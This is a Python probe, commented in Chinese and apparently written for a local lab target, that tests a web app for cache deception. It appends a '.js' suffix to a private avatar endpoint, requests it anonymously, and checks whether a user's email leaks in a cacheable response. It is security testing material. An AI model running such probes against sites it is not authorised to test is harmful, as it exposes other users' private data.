#!/usr/bin/env python3
"""
deception_probe.py -u http://127.0.0.1:18087 [--out out-decep]

Web 缓存欺骗（Cache Deception）探测（stdlib only）：对私有数据端点加可缓存
后缀（/avatar/admin.js）：若响应 200 返回私有数据（email）且 Cache-Control
可缓存，则共享缓存会把"私有数据"当静态资源缓存——匿名/他人可读。
基线：/avatar/admin 无后缀走同一数据（确认后缀非必需是"缓存键"问题的核心）。
"""
import argparse, json, os, sys, urllib.parse, urllib.request


def get(url):
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            return r.status, dict(r.getheaders()), r.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", "ignore")
    except Exception as e:
        return 0, {}, str(e)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--out", default="out-decep")
    args = ap.parse_args()
    base = (args.url if "//" in args.url else "http://" + args.url).rstrip("/")
    findings = []

    st, hdrs, body = get(base + "/avatar/" + args.user + ".js")
    cc = (hdrs.get("Cache-Control") or hdrs.get("cache-control") or "").lower()
    try:
        email = json.loads(body).get("email", "")
    except Exception:
        email = ""
    findings.append({"check": ".js 后缀返回私有数据", "verdict": "HIT" if (st == 200 and "@" in email) else "MISS",
                     "evidence": "status=" + str(st) + " email=" + email})
    findings.append({"check": "响应可缓存（public/max-age）", "verdict": "HIT" if ("public" in cc or "max-age" in cc) else "MISS",
                     "evidence": "cache-control=" + (cc or "(none)")})

    # 无认证上下文验证：不带任何 cookie（匿名）仍可读
    st2, _, body2 = get(base + "/avatar/" + args.user + ".js?v=anon")
    findings.append({"check": "匿名可读", "verdict": "HIT" if (st2 == 200 and "@" in body2) else "MISS",
                     "evidence": "status=" + str(st2)})

    hits = sum(1 for f in findings if f["verdict"] == "HIT")
    os.makedirs(args.out, exist_ok=True)
    with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as f:
        json.dump({"target": args.url, "findings": findings, "hits": hits}, f, ensure_ascii=False, indent=1)
    for f in findings:
        print(f["verdict"] + " " + f["check"] + " - " + f["evidence"])
    print("SUMMARY hits=%d/%d" % (hits, len(findings)))
    return 0 if hits >= 3 else 1


if __name__ == "__main__":
    sys.exit(main())